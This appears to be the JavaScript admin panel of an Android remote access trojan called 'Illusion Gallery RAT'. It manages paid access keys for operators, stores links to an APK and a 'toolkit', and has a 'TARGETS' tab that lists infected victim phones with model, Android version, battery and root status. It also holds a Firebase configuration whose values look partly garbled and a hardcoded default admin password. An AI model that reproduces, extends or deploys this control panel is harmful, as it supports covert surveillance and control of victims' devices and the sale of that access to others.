// ============================================================
// ILLUSION GALLERY RAT — ADMIN PANEL v2.5
// Access key display toggle only (no key shown in admin)
// ============================================================

const MASTER_FIREBASE_CONFIG = {
  apiKey: "AIzaSyDRC4HOLZWixRjuJgAUpPK6jHBhhggjzmUo_9A",
  authDomain: "gallery-rat-2b7e1.fireggbaseapp.com",
  databaseURL: "https://gallery-rat-2b7e1-dhgvgefault-rtdb.firebaseio.com",
  projectId: "gallery-rggat-2b7e1",
  storageBucket: "gallery-rat-2b7vge1.firebasestorage.app",
  messagingSenderId: "7684934gg78089",
  appId: "1:768493478089:web:b4gg594a3ec1d745b8172d18"
};

const DEFAULT_ADMIN_USERNAME = "admin";
const DEFAULT_ADMIN_PASSWORD = "illusion123";

var ADMIN_USERNAME = DEFAULT_ADMIN_USERNAME;
var ADMIN_PASSWORD = DEFAULT_ADMIN_PASSWORD;

var masterApp = null;
var masterDB = null;
try {
  masterApp = firebase.initializeApp(MASTER_FIREBASE_CONFIG, "admin-master");
  masterDB = masterApp.database();
  console.log('[ADMIN] ✅ Master Firebase initialized');
} catch (e) {
  console.error('[ADMIN] ❌ Master init failed:', e);
}

var keysListenerRef = null;
var targetsListenerRef = null;
var CREDENTIALS_LOADED = false;

/* URL NORMALIZER */
function normalizeSocialUrl(raw) {
  if (!raw) return '';
  var url = String(raw).trim();
  if (!url) return '';
  if (/^https?:\/\//i.test(url)) return url;
  var tgMatch = url.match(/^tg:(?:\/\/)?(?:resolve\?domain=)?([a-zA-Z0-9_]+)/i);
  if (tgMatch) return 'https://t.me/' + tgMatch[1];
  var waMatch = url.match(/^(?:whatsapp:|wa\.me\/)([0-9]+)/i);
  if (waMatch) return 'https://wa.me/' + waMatch[1];
  if (/^[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}\//.test(url)) return 'https://' + url;
  if (/^[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$/.test(url)) return 'https://' + url;
  return url;
}

function loadAdminCredentials(cb) {
  if (!masterDB) { if (cb) cb(); return; }
  masterDB.ref("settings/admin").once("value").then(function(snap) {
    if (snap.exists()) {
      var d = snap.val();
      if (d.username) ADMIN_USERNAME = d.username;
      if (d.password) ADMIN_PASSWORD = d.password;
    }
    CREDENTIALS_LOADED = true;
    if (cb) cb();
  }).catch(function() {
    CREDENTIALS_LOADED = true;
    if (cb) cb();
  });
}

function adminLogin() {
  var u = document.getElementById('admin-user').value.trim();
  var p = document.getElementById('admin-pass').value.trim();
  var errEl = document.getElementById('admin-login-error');
  errEl.textContent = '';
  errEl.classList.remove('success');

  if (!u || !p) { errEl.textContent = '⚠️ Enter username and password'; return; }

  if (!CREDENTIALS_LOADED) {
    errEl.textContent = '⏳ Loading credentials...';
    loadAdminCredentials(function() { adminLogin(); });
    return;
  }

  if (u === ADMIN_USERNAME && p === ADMIN_PASSWORD) {
    errEl.textContent = '✅ Login successful...';
    errEl.classList.add('success');
    setTimeout(function() {
      document.getElementById('admin-login-overlay').style.display = 'none';
      document.getElementById('admin-dashboard').style.display = 'block';
      startAdminPanel();
    }, 400);
  } else {
    errEl.textContent = '❌ Invalid credentials';
  }
}

function adminLogout() {
  if (!confirm('Logout from admin panel?')) return;
  location.reload();
}

function switchTab(tabId, btn) {
  document.querySelectorAll('.admin-tab-content').forEach(function(t) { t.classList.remove('active'); });
  document.querySelectorAll('.admin-tab').forEach(function(t) { t.classList.remove('active'); });
  document.getElementById(tabId).classList.add('active');
  btn.classList.add('active');

  if (tabId === 'tab-social') loadSocialIntoAdminForm();
  if (tabId === 'tab-showkey') loadShowKeyConfig();
  if (tabId === 'tab-targets') loadTargets();
  if (tabId === 'tab-settings') prefillPasswordForm();
}

function prefillPasswordForm() {
  var el = document.getElementById('pwd-current-user');
  if (el && !el.value) el.value = ADMIN_USERNAME;
}

function startAdminPanel() {
  document.getElementById('info-project').textContent = MASTER_FIREBASE_CONFIG.projectId;
  document.getElementById('info-db').textContent = MASTER_FIREBASE_CONFIG.databaseURL.replace('https://', '');
  document.getElementById('info-status').textContent = 'CONNECTED';
  document.getElementById('info-status').style.color = '#00ff88';

  loadAccessKeys();
  loadSocialIntoAdminForm();
  loadShowKeyConfig();
}

/* ============ PASSWORD ============ */
function changeAdminPassword() {
  var curUser = document.getElementById('pwd-current-user').value.trim();
  var curPass = document.getElementById('pwd-current-pass').value.trim();
  var newUser = document.getElementById('pwd-new-user').value.trim();
  var newPass = document.getElementById('pwd-new-pass').value.trim();
  var confirmPass = document.getElementById('pwd-confirm-pass').value.trim();
  var statusEl = document.getElementById('pwd-status');
  statusEl.textContent = '';
  statusEl.style.color = '#ffdd00';

  if (!curUser || !curPass) { statusEl.textContent = '⚠️ Enter current credentials'; statusEl.style.color = '#ff6b6b'; return; }
  if (curUser !== ADMIN_USERNAME) { statusEl.textContent = '❌ Wrong username'; statusEl.style.color = '#ff6b6b'; return; }
  if (curPass !== ADMIN_PASSWORD) { statusEl.textContent = '❌ Wrong password'; statusEl.style.color = '#ff6b6b'; return; }
  if (!newUser && !newPass) { statusEl.textContent = '⚠️ Enter new username or password'; statusEl.style.color = '#ff6b6b'; return; }
  if (newPass && newPass.length < 6) { statusEl.textContent = '❌ Min 6 chars'; statusEl.style.color = '#ff6b6b'; return; }
  if (newPass && newPass !== confirmPass) { statusEl.textContent = '❌ Passwords do not match'; statusEl.style.color = '#ff6b6b'; return; }

  var finalUser = newUser || ADMIN_USERNAME;
  var finalPass = newPass || ADMIN_PASSWORD;

  statusEl.textContent = '⏳ Saving...';
  masterDB.ref("settings/admin").set({ username: finalUser, password: finalPass, updatedAt: Date.now() })
    .then(function() {
      ADMIN_USERNAME = finalUser;
      ADMIN_PASSWORD = finalPass;
      statusEl.textContent = '✅ Updated!';
      statusEl.style.color = '#00ff88';
      document.getElementById('pwd-current-pass').value = '';
      document.getElementById('pwd-new-user').value = '';
      document.getElementById('pwd-new-pass').value = '';
      document.getElementById('pwd-confirm-pass').value = '';
      document.getElementById('pwd-current-user').value = finalUser;
      showAdminDialog('SUCCESS', 'Updated!\n\nUsername: ' + finalUser);
      setTimeout(function() { statusEl.textContent = ''; }, 4000);
    })
    .catch(function(e) { statusEl.textContent = '❌ ' + e.message; statusEl.style.color = '#ff6b6b'; });
}

function resetAdminCredentials() {
  if (!confirm('Reset admin credentials to DEFAULT?')) return;
  masterDB.ref("settings/admin").remove().then(function() {
    ADMIN_USERNAME = DEFAULT_ADMIN_USERNAME;
    ADMIN_PASSWORD = DEFAULT_ADMIN_PASSWORD;
    prefillPasswordForm();
    showAdminDialog('SUCCESS', 'Reset:\n' + DEFAULT_ADMIN_USERNAME + ' / ' + DEFAULT_ADMIN_PASSWORD);
  }).catch(function(e) { showAdminDialog('ERROR', e.message); });
}

/* ============ ACCESS KEYS ============ */
function generateRandomKey() {
  var chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
  var key = 'IGR-';
  for (var i = 0; i < 10; i++) key += chars.charAt(Math.floor(Math.random() * chars.length));
  document.getElementById('key-value').value = key;
}

function createAccessKey() {
  if (!masterDB) { showAdminDialog('ERROR', 'Firebase not connected'); return; }
  var name = document.getElementById('key-name').value.trim().toUpperCase();
  var key = document.getElementById('key-value').value.trim().toUpperCase();
  var days = parseInt(document.getElementById('key-expire-days').value) || 30;
  var notes = document.getElementById('key-notes').value.trim();
  var display = document.getElementById('key-display').checked;

  if (!name) { showAdminDialog('ERROR', 'Enter key name'); return; }
  if (!key) { showAdminDialog('ERROR', 'Enter access key'); return; }

  var now = Date.now();
  masterDB.ref("access_keys/" + key).set({
    name: name,
    key: key,
    display: display,
    createdAt: now,
    expireAt: now + (days * 24 * 60 * 60 * 1000),
    notes: notes,
    lastLogin: 0,
    active: true
  }).then(function() {
    showAdminDialog('SUCCESS',
      'Key created for ' + name + '\n\nDisplay: ' + (display ? 'ON' : 'OFF'));
    document.getElementById('key-name').value = '';
    document.getElementById('key-value').value = '';
    document.getElementById('key-notes').value = '';
    document.getElementById('key-display').checked = true;
  }).catch(function(e) { showAdminDialog('ERROR', e.message); });
}

/* ⚠️ KEY CODE ABHI ADMIN ME NAHI DIKHEGA — sirf name, display status aur toggle */
function loadAccessKeys() {
  if (!masterDB) return;
  if (keysListenerRef) { try { keysListenerRef.off(); } catch(e) {} }

  keysListenerRef = masterDB.ref("access_keys");
  keysListenerRef.on("value", function(snap) {
    var listEl = document.getElementById('keys-list');
    var countEl = document.getElementById('keys-count');

    if (!snap.exists()) {
      listEl.innerHTML = '<div class="admin-empty">No keys. Create one above.</div>';
      countEl.textContent = '0';
      document.getElementById('info-keys').textContent = '0';
      return;
    }
    var data = snap.val();
    var keys = Object.keys(data);
    countEl.textContent = keys.length;
    document.getElementById('info-keys').textContent = keys.length;

    var html = '';
    keys.forEach(function(k) {
      var d = data[k];
      var expired = d.expireAt && Date.now() > d.expireAt;
      var statusClass = expired ? 'expired' : 'active';
      var displayOn = d.display !== false;

      html += '<div class="admin-key-item ' + statusClass + '">' +
        '<div class="admin-key-header">' +
          '<span class="admin-key-name">' + (d.name || 'UNKNOWN') + '</span>' +
          '<span class="admin-key-status ' + statusClass + '">' + (expired ? 'EXPIRED' : 'ACTIVE') + '</span>' +
        '</div>' +
        '<div class="admin-key-info">' +
          '<span><i class="fas fa-calendar"></i> Created: ' + formatDate(d.createdAt) + '</span>' +
          '<span><i class="fas fa-clock"></i> Expires: ' + formatDate(d.expireAt) + '</span>' +
          (d.lastLogin ? '<span><i class="fas fa-sign-in-alt"></i> Last Login: ' + formatDate(d.lastLogin) + '</span>' : '') +
        '</div>' +
        (d.notes ? '<div class="admin-key-notes">📝 ' + d.notes + '</div>' : '') +
        '<div class="admin-key-actions">' +
          '<button class="' + (displayOn ? 'admin-btn-secondary' : 'admin-btn-danger') + '" onclick="toggleKeyDisplay(\'' + k + '\', ' + displayOn + ')">' +
            '<i class="fas fa-eye' + (displayOn ? '' : '-slash') + '"></i> DISPLAY ' + (displayOn ? 'ON' : 'OFF') +
          '</button>' +
          '<button class="admin-btn-danger" onclick="deleteAccessKey(\'' + k + '\')"><i class="fas fa-trash"></i> DELETE</button>' +
          '<button class="admin-btn-secondary" onclick="extendAccessKey(\'' + k + '\')"><i class="fas fa-clock"></i> +30 DAYS</button>' +
        '</div>' +
      '</div>';
    });
    listEl.innerHTML = html;
  }, function(e) {
    document.getElementById('keys-list').innerHTML = '<div class="admin-empty">⚠️ ' + e.message + '</div>';
  });
}

function toggleKeyDisplay(key, currentlyOn) {
  var newVal = !currentlyOn;
  masterDB.ref("access_keys/" + key + "/display").set(newVal)
    .then(function() {
      showAdminDialog('SUCCESS', 'Display ' + (newVal ? 'ENABLED' : 'DISABLED'));
    })
    .catch(function(e) { showAdminDialog('ERROR', e.message); });
}

function deleteAccessKey(key) {
  if (!confirm('Delete this key?')) return;
  masterDB.ref("access_keys/" + key).remove()
    .then(function() { showAdminDialog('SUCCESS', 'Key deleted'); })
    .catch(function(e) { showAdminDialog('ERROR', e.message); });
}

function extendAccessKey(key) {
  masterDB.ref("access_keys/" + key + "/expireAt").once("value").then(function(snap) {
    var current = snap.val() || Date.now();
    return masterDB.ref("access_keys/" + key + "/expireAt").set(current + 30 * 24 * 60 * 60 * 1000);
  }).then(function() { showAdminDialog('SUCCESS', 'Extended 30 days'); })
    .catch(function(e) { showAdminDialog('ERROR', e.message); });
}

function clearAllKeys() {
  if (!confirm('DELETE ALL KEYS?')) return;
  if (!confirm('Sure?')) return;
  masterDB.ref("access_keys").remove()
    .then(function() { showAdminDialog('SUCCESS', 'All keys deleted'); })
    .catch(function(e) { showAdminDialog('ERROR', e.message); });
}

/* ============ SOCIAL LINKS ============ */
function saveSocialLinks() {
  if (!masterDB) { showAdminDialog('ERROR', 'Firebase not connected'); return; }

  var btn = document.getElementById('social-save-btn');
  var statusEl = document.getElementById('social-status');

  var rawLinks = {
    forget:   document.getElementById('admin-forget').value.trim(),
    telegram: document.getElementById('admin-telegram').value.trim(),
    youtube:  document.getElementById('admin-youtube').value.trim(),
    apk:      document.getElementById('admin-apk').value.trim(),
    toolkit:  document.getElementById('admin-toolkit').value.trim()
  };

  var links = {};
  Object.keys(rawLinks).forEach(function(k) {
    links[k] = normalizeSocialUrl(rawLinks[k]);
    links[k + '_enabled'] = document.getElementById('enable-' + k).checked;
  });

  document.getElementById('admin-forget').value   = links.forget;
  document.getElementById('admin-telegram').value = links.telegram;
  document.getElementById('admin-youtube').value  = links.youtube;
  document.getElementById('admin-apk').value      = links.apk;
  document.getElementById('admin-toolkit').value  = links.toolkit;

  if (btn) { btn.disabled = true; btn.innerHTML = '<i class="fas fa-spinner fa-spin"></i> SAVING...'; }
  statusEl.textContent = '⏳ Saving...';
  statusEl.style.color = '#ffdd00';

  masterDB.ref("settings/social").set(links)
    .then(function() {
      statusEl.textContent = '✅ Saved!';
      statusEl.style.color = '#00ff88';
      if (btn) { btn.disabled = false; btn.innerHTML = '<i class="fas fa-save"></i> SAVE ALL LINKS'; }
      showAdminDialog('SUCCESS', 'All 5 links + toggles saved!');
      setTimeout(function() { statusEl.textContent = ''; }, 3000);
    })
    .catch(function(e) {
      statusEl.textContent = '❌ ' + e.message;
      statusEl.style.color = '#ff6b6b';
      if (btn) { btn.disabled = false; btn.innerHTML = '<i class="fas fa-save"></i> SAVE ALL LINKS'; }
      showAdminDialog('ERROR', e.message);
    });
}

function loadSocialIntoAdminForm() {
  if (!masterDB) return;
  var statusEl = document.getElementById('social-status');
  if (statusEl) { statusEl.textContent = '⏳ Loading...'; statusEl.style.color = '#ffdd00'; }

  masterDB.ref("settings/social").once("value").then(function(s) {
    if (!s.exists()) {
      if (statusEl) { statusEl.textContent = '⚠️ No links yet'; statusEl.style.color = '#ffaa00'; }
      return;
    }
    var v = s.val();
    var fields = ['forget','telegram','youtube','apk','toolkit'];
    var loaded = 0;
    fields.forEach(function(k) {
      var input = document.getElementById('admin-' + k);
      var toggle = document.getElementById('enable-' + k);
      if (input) { input.value = v[k] || ''; if (v[k]) loaded++; }
      if (toggle) toggle.checked = v[k + '_enabled'] !== false;
    });
    if (statusEl) {
      statusEl.textContent = '✅ Loaded ' + loaded + '/' + fields.length + ' links';
      statusEl.style.color = '#00ff88';
      setTimeout(function() { statusEl.textContent = ''; }, 2500);
    }
  }).catch(function(e) {
    if (statusEl) { statusEl.textContent = '❌ ' + e.message; statusEl.style.color = '#ff6b6b'; }
  });
}

function testSocialLink(inputId) {
  var el = document.getElementById(inputId);
  if (!el) return;
  var raw = el.value.trim();
  if (!raw) { showAdminDialog('ERROR', 'Enter a URL first'); return; }
  var normalized = normalizeSocialUrl(raw);
  el.value = normalized;
  if (!/^https?:\/\//i.test(normalized)) {
    showAdminDialog('ERROR', 'Could not normalize:\n' + raw);
    return;
  }
  showAdminDialog('TEST LINK', 'Opening:\n\n' + normalized);
  setTimeout(function() { window.open(normalized, '_blank', 'noopener,noreferrer'); }, 700);
}

function clearSocialLink(inputId) {
  var el = document.getElementById(inputId);
  if (!el) return;
  if (!confirm('Clear this link?')) return;
  el.value = '';
}

/* ============ SHOW KEY CONFIG ============ */
function saveShowKeyConfig() {
  if (!masterDB) { showAdminDialog('ERROR', 'Firebase not connected'); return; }
  var statusEl = document.getElementById('sk-status');
  var btn = document.getElementById('sk-save-btn');

  var cfg = {
    pageTitle:    document.getElementById('sk-page-title').value.trim() || 'SHOW KEY',
    pageSubtitle: document.getElementById('sk-page-subtitle').value.trim() || 'ACCESS KEY INFORMATION',
    keyLabel:     document.getElementById('sk-key-label').value.trim() || 'YOUR ACCESS KEY',
    copyBtnText:  document.getElementById('sk-copy-text').value.trim() || 'COPY KEY',
    descHeading:  document.getElementById('sk-desc-heading').value.trim() || 'INFORMATION',
    description:  document.getElementById('sk-description').value.trim(),
    telegramEnabled: document.getElementById('sk-enable-telegram').checked,
    youtubeEnabled:  document.getElementById('sk-enable-youtube').checked,
    apkEnabled:      document.getElementById('sk-enable-apk').checked,
    toolkitEnabled:  document.getElementById('sk-enable-toolkit').checked,
    forgetEnabled:   document.getElementById('sk-enable-forget').checked
  };

  if (btn) { btn.disabled = true; btn.innerHTML = '<i class="fas fa-spinner fa-spin"></i> SAVING...'; }
  statusEl.textContent = '⏳ Saving...';
  statusEl.style.color = '#ffdd00';

  masterDB.ref('settings/showkey').set(cfg)
    .then(function() {
      statusEl.textContent = '✅ Saved!';
      statusEl.style.color = '#00ff88';
      if (btn) { btn.disabled = false; btn.innerHTML = '<i class="fas fa-save"></i> SAVE SHOW KEY CONFIG'; }
      showAdminDialog('SUCCESS', 'Show Key config saved!');
      setTimeout(function() { statusEl.textContent = ''; }, 3000);
    })
    .catch(function(e) {
      statusEl.textContent = '❌ ' + e.message;
      statusEl.style.color = '#ff6b6b';
      if (btn) { btn.disabled = false; btn.innerHTML = '<i class="fas fa-save"></i> SAVE SHOW KEY CONFIG'; }
      showAdminDialog('ERROR', e.message);
    });
}

function loadShowKeyConfig() {
  if (!masterDB) return;
  var statusEl = document.getElementById('sk-status');
  if (statusEl) { statusEl.textContent = '⏳ Loading...'; statusEl.style.color = '#ffdd00'; }

  masterDB.ref('settings/showkey').once('value').then(function(snap) {
    if (!snap.exists()) {
      if (statusEl) { statusEl.textContent = '⚠️ No config — using defaults'; statusEl.style.color = '#ffaa00'; }
      return;
    }
    var c = snap.val();
    if (c.pageTitle)    document.getElementById('sk-page-title').value = c.pageTitle;
    if (c.pageSubtitle) document.getElementById('sk-page-subtitle').value = c.pageSubtitle;
    if (c.keyLabel)     document.getElementById('sk-key-label').value = c.keyLabel;
    if (c.copyBtnText)  document.getElementById('sk-copy-text').value = c.copyBtnText;
    if (c.descHeading)  document.getElementById('sk-desc-heading').value = c.descHeading;
    if (c.description)  document.getElementById('sk-description').value = c.description;

    document.getElementById('sk-enable-telegram').checked = c.telegramEnabled !== false;
    document.getElementById('sk-enable-youtube').checked  = c.youtubeEnabled  !== false;
    document.getElementById('sk-enable-apk').checked      = c.apkEnabled      !== false;
    document.getElementById('sk-enable-toolkit').checked  = c.toolkitEnabled  !== false;
    document.getElementById('sk-enable-forget').checked   = c.forgetEnabled   !== false;

    if (statusEl) {
      statusEl.textContent = '✅ Loaded';
      statusEl.style.color = '#00ff88';
      setTimeout(function() { statusEl.textContent = ''; }, 2500);
    }
  }).catch(function(e) {
    if (statusEl) { statusEl.textContent = '❌ ' + e.message; statusEl.style.color = '#ff6b6b'; }
  });
}

function previewShowKey() {
  window.open('showkey.html', '_blank', 'noopener,noreferrer');
}

/* ============ TARGETS ============ */
function loadTargets() {
  if (!masterDB) return;
  if (targetsListenerRef) { try { targetsListenerRef.off(); } catch(e) {} }

  var listEl = document.getElementById('admin-targets-list');
  listEl.innerHTML = '<div class="admin-empty">Loading...</div>';

  targetsListenerRef = masterDB.ref("/online/onlinetheoneandonly");
  targetsListenerRef.on("value", function(snap) {
    if (!snap.exists()) {
      listEl.innerHTML = '<div class="admin-empty">No targets online</div>';
      document.getElementById('targets-count').textContent = '0';
      return;
    }
    var data = snap.val();
    var keys = Object.keys(data);
    document.getElementById('targets-count').textContent = keys.length;

    var html = '';
    keys.forEach(function(k) {
      var d = data[k];
      var dev = d.device || {};
      html += '<div class="admin-target-item">' +
        '<div class="admin-target-header">' +
          '<span class="admin-target-model">' + (dev.phone || 'UNKNOWN') + '</span>' +
          '<span class="admin-target-android">Android ' + (dev.android || '?') + '</span>' +
        '</div>' +
        '<div class="admin-target-info">' +
          '<span><i class="fas fa-bolt"></i> Battery: ' + (dev.battery || '?') + '%</span>' +
          '<span><i class="fas fa-shield"></i> Rooted: ' + (dev.rooted || 'NO') + '</span>' +
          '<span><i class="fas fa-id-badge"></i> ID: ' + (dev.id || k) + '</span>' +
        '</div>' +
      '</div>';
    });
    listEl.innerHTML = html;
  }, function(e) {
    listEl.innerHTML = '<div class="admin-empty">⚠️ ' + e.message + '</div>';
  });
}

/* ============ HELPERS ============ */
function formatDate(ts) {
  if (!ts) return 'N/A';
  var d = new Date(ts);
  var day = String(d.getDate()).padStart(2, '0');
  var months = ['Jan','Feb','Mar','Apr','May','Jun','Jul','Aug','Sep','Oct','Nov','Dec'];
  return day + ' ' + months[d.getMonth()] + ' ' + d.getFullYear() + ' ' +
         String(d.getHours()).padStart(2,'0') + ':' + String(d.getMinutes()).padStart(2,'0');
}

function showAdminDialog(title, msg) {
  document.getElementById('admin-dialog-title').textContent = title;
  document.getElementById('admin-dialog-msg').textContent = msg;
  document.getElementById('admin-dialog').style.display = 'flex';
}

function closeAdminDialog() {
  document.getElementById('admin-dialog').style.display = 'none';
}

/* BG */
(function createNeonBg() {
  var bg = document.getElementById('code-bg'); if (!bg) return;
  var colors = ['rgb(255,255,0)','rgb(255,220,0)','rgb(255,190,0)','rgb(255,240,0)'];
  for (var i = 0; i < 40; i++) {
    var s = document.createElement('div'); s.className = 'neon-shape';
    var c = colors[Math.floor(Math.random()*colors.length)];
    s.style.background = c;
    s.style.boxShadow = '0 0 20px ' + c + ', 0 0 40px ' + c;
    s.style.left = Math.random()*100 + '%';
    s.style.top = Math.random()*100 + '%';
    s.style.width = (4 + Math.random()*12) + 'px';
    s.style.height = s.style.width;
    s.style.animationDuration = (3 + Math.random()*5) + 's';
    s.style.animationDelay = (Math.random()*8) + 's';
    if (Math.random() > 0.5) s.style.borderRadius = '50%';
    bg.appendChild(s);
  }
})();

window.addEventListener('load', function() {
  loadAdminCredentials(function() {
    console.log('[ADMIN] Ready. Username:', ADMIN_USERNAME);
  });
});